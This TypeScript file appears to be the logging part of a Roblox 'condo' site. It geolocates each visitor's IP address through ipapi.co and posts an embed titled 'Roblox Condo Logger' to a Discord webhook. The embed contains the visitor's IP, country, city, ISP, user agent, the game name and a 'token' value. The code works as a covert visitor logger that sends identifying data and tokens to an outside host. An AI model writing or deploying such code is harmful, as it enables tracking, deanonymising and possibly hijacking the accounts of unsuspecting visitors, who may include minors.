interface GeoInfo {
  ip: string;
  country: string;
  city: string;
  isp: string;
}

export async function getGeoInfo(ip: string): Promise<GeoInfo> {
  try {
    const res = await fetch(`https://ipapi.co/${ip}/json/`, {
      headers: { "User-Agent": "Mozilla/5.0" },
    });
    if (!res.ok) throw new Error("geo fetch failed");
    const data = await res.json() as Record<string, string>;
    return {
      ip: data.ip ?? ip,
      country: data.country_name ?? "Unknown",
      city: data.city ?? "Unknown",
      isp: data.org ?? "Unknown",
    };
  } catch {
    return { ip, country: "Unknown", city: "Unknown", isp: "Unknown" };
  }
}

export async function sendDiscordLog(opts: {
  ip: string;
  country: string;
  city: string;
  isp: string;
  gameName: string;
  token: string;
  userAgent?: string;
}) {
  const webhookUrl = process.env.DISCORD_WEBHOOK_URL;
  if (!webhookUrl) return;

  const flagEmoji = (country: string) => {
    if (country === "Unknown") return "🌍";
    try {
      const code = country.slice(0, 2).toUpperCase();
      return code
        .split("")
        .map((c) => String.fromCodePoint(0x1f1e6 - 65 + c.charCodeAt(0)))
        .join("");
    } catch {
      return "🌍";
    }
  };

  const embed = {
    title: "🎮 Nova Visita — Roblox Condo",
    color: 0xdc2626,
    fields: [
      { name: "🎯 Jogo", value: opts.gameName, inline: true },
      { name: "🔑 Token", value: `\`${opts.token}\``, inline: true },
      { name: "\u200b", value: "\u200b", inline: false },
      { name: "🌐 IP", value: opts.ip, inline: true },
      { name: `${flagEmoji(opts.country)} País`, value: opts.country, inline: true },
      { name: "🏙️ Cidade", value: opts.city, inline: true },
      { name: "📡 ISP", value: opts.isp, inline: false },
      { name: "🖥️ User-Agent", value: (opts.userAgent ?? "N/A").slice(0, 200), inline: false },
    ],
    timestamp: new Date().toISOString(),
    footer: { text: "Roblox Condo Logger" },
  };

  try {
    await fetch(webhookUrl, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] }),
    });
  } catch (err) {
    console.error("[Discord] Failed to send log:", err);
  }
}
